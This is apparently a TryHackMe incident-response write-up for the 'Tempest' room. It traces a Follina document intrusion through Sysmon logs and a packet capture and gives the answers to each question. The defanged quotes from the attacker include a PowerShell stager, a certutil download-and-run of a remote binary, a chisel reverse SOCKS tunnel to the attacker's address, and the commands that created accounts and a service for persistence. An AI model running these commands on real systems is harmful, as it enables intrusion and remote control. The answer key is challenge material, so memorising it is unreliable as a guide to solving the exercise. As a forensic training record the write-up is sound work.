# TryHackMe Room: Tempest

**Path:** SOC Level 1  
**Module Type:** Challenge + Practical (Incident Response)  
**Difficulty:** Intermediate  
**Status:** Completed  

---

# Summary

An incident response challenge on the compromised machine **TEMPEST**, using endpoint logs and a packet capture to follow an intrusion from a document to full control.

It covers:

- Verifying evidence by hash
- Malicious document execution (Follina)
- Stage 2 payload and C2 traffic
- Internal reconnaissance and tunnelling
- Privilege escalation and persistence

> Endpoint logs say **what ran**, the capture says **what was sent**

Attacker URLs and addresses are defanged.

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | Scenario | ✔ |
| 2 | Preparation: Log Analysis | Correlation | ✔ |
| 3 | Preparation: Tools and Artifacts | Integrity | ✔ |
| 4 | Initial Access: Malicious Document | Word and Follina | ✔ |
| 5 | Initial Access: Stage 2 | Autostart payload | ✔ |
| 6 | Malicious Document Traffic | C2 in PCAP | ✔ |
| 7 | Internal Reconnaissance | Discovery and proxy | ✔ |
| 8 | Privilege Escalation | PrintSpoofer | ✔ |
| 9 | Actions on Objective | Persistence | ✔ |

---

# Key Concepts Covered

- Process trees by `ProcessID` and `ParentProcessID`
- Decoding encoded commands and C2 traffic
- Reverse SOCKS proxy
- `SeImpersonatePrivilege`
- Account and service persistence

---

# Room Notes & Task Breakdown

Artefacts: `capture.pcapng`, `sysmon.evtx` and `windows.evtx` in `Desktop\Incident Files`.

---

## Task 3: Preparation: Tools and Artifacts

**Room Objective:**  
Confirm the evidence and parse the logs.

---

### Key Learning

- Hash the evidence, then parse it
- Keep original files unchanged
- Timeline Explorer filters quickly

---

```powershell
Get-FileHash -Algorithm SHA256 .\capture.pcapng
.\EvtxECmd.exe -f 'C:\Users\user\Desktop\Incident Files\sysmon.evtx' --csv 'C:\Users\user\Desktop\Incident Files' --csvf sysmon.csv
```

The CSV opens in Timeline Explorer. SysmonView draws process relationships from an XML export.

---

Verifying hashes first means every finding can be tied to unchanged files. Converting EVTX to CSV lets thousands of events be filtered by column.

---

### Q1: What is the SHA256 hash of the capture.pcapng file?

`CB3A1E6ACFB246F256FBFEFDB6F494941AA30A5A7C3F5258C3E63CFA27A23DC6`

**Explanation:**  
Records that the capture is the expected file.

---

### Q2: What is the SHA256 hash of the sysmon.evtx file?

`665DC3519C2C235188201B5A8594FEA205C3BCBC75193363B87D2837ACA3C91F`

**Explanation:**  
Same integrity check.

---

### Q3: What is the SHA256 hash of the windows.evtx file?

`D0279D5292BC5B25595115032820C978838678F4333B725998CFE9253E186D60`

**Explanation:**  
Same integrity check.

---

### Insight

> Integrity first, analysis second

---

### Common Struggles

- Opening evidence without recording its hash

---

## Task 4: Initial Access: Malicious Document

**Room Objective:**  
Follow the children of `WinWord.exe`.

---

### Key Learning

- Start at Word and follow its children
- DNS events give the domain and address
- The document name anchors the search

---

The alert says a `.doc` was downloaded with `chrome.exe` and then ran a chain of commands. Sysmon event 1 (process) and 22 (DNS) carry most of it.

---

The document is the first known bad object, so its process ID is the root of the search. DNS events around the same time give the delivery infrastructure.

---

### Q1: What is the file name of the malicious document?

`free_magicules.doc`

**Explanation:**  
Opened by Word after the download.

---

### Q2: What is the name of the compromised user and machine?

`benimaru-TEMPEST`

**Explanation:**  
From the event's user and computer fields.

---

### Q3: What is the PID of the Microsoft Word process that opened the document?

`496`

**Explanation:**  
The root of the malicious process tree.

---

### Q4: What IPv4 address was resolved by the malicious domain?

`167[.]71[.]199[.]191`

**Explanation:**  
From the DNS query event.

---

### Q5: What is the base64 encoded string in the malicious payload executed by the document?

The encoded string is left out so this file does not carry a live payload. Decoded, it begins:

```text
$app=[Environment]::GetFolderPath('ApplicationData');
cd "$app\Microsoft\Windows\Start Menu\Programs\Startup";
iwr hxxp://phishteam[.]xyz/02dcf07/update.zip -outfile update.zip;
Expand-Archive .\update.zip -DestinationPath .; ...
```

**Explanation:**  
It downloads an archive into the Startup folder and extracts it there.

---

### Q6: What is the CVE number of the exploit used for remote code execution?

`2022-30190`

**Explanation:**  
Follina, abuse of the Microsoft Support Diagnostic Tool from a document.

---

### Insight

> One known PID anchors the whole timeline

---

### Common Struggles

- Searching the whole log by keyword only

---

## Task 5: Initial Access: Stage 2 Execution

**Room Objective:**  
Find what ran at the next logon.

---

### Key Learning

- Autostart payloads run under `explorer.exe`
- Check file creation events too
- The payload is downloaded then run

---

Autostart entries run with `explorer.exe` as parent, so I checked its children and the file creation events after the document ran.

---

The gap between the document and this stage is a user logon, so the search moves forward in time and changes parent.

---

### Q1: What is the full target path of the payload written on the system?

`C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`

**Explanation:**  
Matches the decoded command.

---

### Q2: What command is executed upon successful login?

```text
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -noni certutil -urlcache -split -f 'hxxp://phishteam[.]xyz/02dcf07/first.exe' C:\Users\Public\Downloads\first.exe; C:\Users\Public\Downloads\first.exe
```

**Explanation:**  
Hidden PowerShell uses `certutil` to download and then runs the file.

---

### Q3: What is the SHA256 hash of the stage 2 binary?

`CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8`

**Explanation:**  
From the Sysmon hash field.

---

### Q4: What domain and port does the stage 2 payload use for C2?

`resolvecyber[.]xyz:80`

**Explanation:**  
From its DNS and network events.

---

### Insight

> A new parent does not mean a new attack

---

### Common Struggles

- Losing the thread at the logon

---

## Task 6: Malicious Document Traffic

**Room Objective:**  
Examine the traffic in Brim and Wireshark.

---

### Key Learning

- The capture shows what the endpoint logs cannot
- Look at URI, parameter and method
- The user agent identifies the build language

---

```text
_path=="http" "<malicious domain>"
```

---

URI paths, parameters and the user agent describe the C2 protocol, and are good material for network signatures.

---

### Q1: What is the URL of the malicious payload embedded in the document?

`hxxp://phishteam[.]xyz/02dcf07/index[.]html`

**Explanation:**  
The request made when the document opened.

---

### Q2: What encoding is used on the C2 connection?

`base64`

**Explanation:**  
Parameter values decode to readable text.

---

### Q3: Which parameter carries the command results?

`q`

**Explanation:**  
Seen in the request URI.

---

### Q4: What URL does the binary connect to for the next command?

`/9ab62b5`

**Explanation:**  
The path polled repeatedly.

---

### Q5: What HTTP method is used by the binary?

`GET`

**Explanation:**  
Both polling and results use it.

---

### Q6: Based on the user agent, what language was used to compile the binary?

`nim`

**Explanation:**  
The user agent names the Nim HTTP client.

---

### Insight

> The C2 design is itself a detection

---

### Common Struggles

- Not decoding the parameter

---

## Task 7: Discovery: Internal Reconnaissance

**Room Objective:**  
Decode the C2 traffic and follow the attacker.

---

### Key Learning

- Decoded traffic is the attacker's session transcript
- Passwords found in files get reused
- A tunnel reaches internal services

---

```text
_path=="http" "<domain>" id.resp_p==<port> | cut ts, host, id.resp_p, uri | sort ts
```

---

Reading commands in order shows intent: look for credentials, find a remote service, tunnel to it.

---

### Q1: What password was discovered in a sensitive file?

`infernotempest`

**Explanation:**  
Visible in decoded command output.

---

### Q2: What listening port could provide a remote shell?

`5985`

**Explanation:**  
WinRM over HTTP.

---

### Q3: What command established the reverse SOCKS proxy?

`C:\Users\benimaru\Downloads\ch.exe client 167[.]71[.]199[.]191:8080 R:socks`

**Explanation:**  
Opens a route from the attacker to services inside the machine.

---

### Q4: What is the SHA256 hash of the proxy binary?

`8A99353662CCAE117D2BB22EFD8C43D7169060450BE413AF763E8AD7522D2451`

**Explanation:**  
From Sysmon.

---

### Q5: What is the name of the tool?

`chisel`

**Explanation:**  
Identified by looking up the hash.

---

### Q6: What service did the attacker use to authenticate?

`winrm`

**Explanation:**  
Shown by the process that followed the proxy.

---

### Insight

> The proxy was chosen to reach a service not exposed outside

---

### Common Struggles

- Reading outputs without the commands that produced them

---

## Task 8: Privilege Escalation

**Room Objective:**  
Find how SYSTEM was reached.

---

### Key Learning

- A privilege the account holds can be enough to reach SYSTEM
- Check privileges after each gain
- Note the new C2 port

---

`SeImpersonatePrivilege` is commonly held by service accounts, and tools such as PrintSpoofer abuse it to obtain a SYSTEM token. Checking token privileges is why the attacker ran discovery first.

---

### Q1: What is the name and SHA256 of the privilege escalation binary?

`spf.exe,8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D`

**Explanation:**  
Downloaded after the attacker checked their privileges.

---

### Q2: What is the name of the tool?

`printspoofer`

**Explanation:**  
Identified from the hash.

---

### Q3: What privilege does the tool exploit?

`SeImpersonatePrivilege`

**Explanation:**  
It lets a process impersonate a more privileged token.

---

### Q4: Which binary was run with the tool to establish a C2 connection?

`final.exe`

**Explanation:**  
Passed to the tool to run as SYSTEM.

---

### Q5: What port does this binary use?

`8080`

**Explanation:**  
Different from the first C2 channel.

---

### Insight

> Privilege discovery predicts the next tool

---

### Common Struggles

- Missing that the second C2 uses another port

---

## Task 9: Actions on Objective

**Room Objective:**  
List every persistence method.

---

### Key Learning

- Accounts and a service: two ways back in
- Event IDs confirm the account changes
- The service starts automatically

---

### Q1: What two accounts were created?

`shion,shuna`

**Explanation:**  
From the command lines.

---

### Q2: What option was missing from the failed attempts?

`/add`

**Explanation:**  
Without it `net user` does not create the account.

---

### Q3: What event ID indicates account creation?

`4720`

**Explanation:**  
Windows Security log.

---

### Q4: What command added an account to the local administrators group?

`net localgroup administrators /add shion`

**Explanation:**  
Grants administrative rights.

---

### Q5: What event ID indicates the addition to a sensitive local group?

`4732`

**Explanation:**  
Member added to a local group.

---

### Q6: What command established persistent administrative access?

`C:\Windows\system32\sc.exe \\TEMPEST create TempestUpdate2 binpath= C:\ProgramData\final.exe start= auto`

**Explanation:**  
An automatic service that starts the C2 binary.

---

### Insight

> The failed commands without `/add` are still evidence of what the attacker intended

---

### Common Struggles

- Losing the chain after the logon, when the parent becomes `explorer.exe`
- Forgetting to decode traffic before searching it
- Mixing up the two C2 channels

---

# Tools / Technologies Introduced

- EvtxECmd, Timeline Explorer, SysmonView
- Wireshark, Brim
- Chisel and PrintSpoofer (attacker tools)

---

# Incident Timeline Cheat Sheet

| Stage | Evidence |
|------|----------|
| Delivery | `free_magicules.doc` |
| Execution | Word, CVE-2022-30190 |
| Stage 2 | Startup folder, `first.exe` |
| C2 | `q` parameter, Nim user agent |
| Tunnel | `ch.exe` |
| Escalation | `spf.exe` |
| Persistence | `shion`, `shuna`, `TempestUpdate2` |

---

# Reflection

This needed everything from the path at once, and the timeline kept me oriented.

> **Document → Payload → C2 → Pivot → SYSTEM → Persist**

### From a SOC / DFIR POV

- Rebuild the host and rotate the exposed password
- Remove both accounts and the service
- Block both C2 domains and hunt for them elsewhere
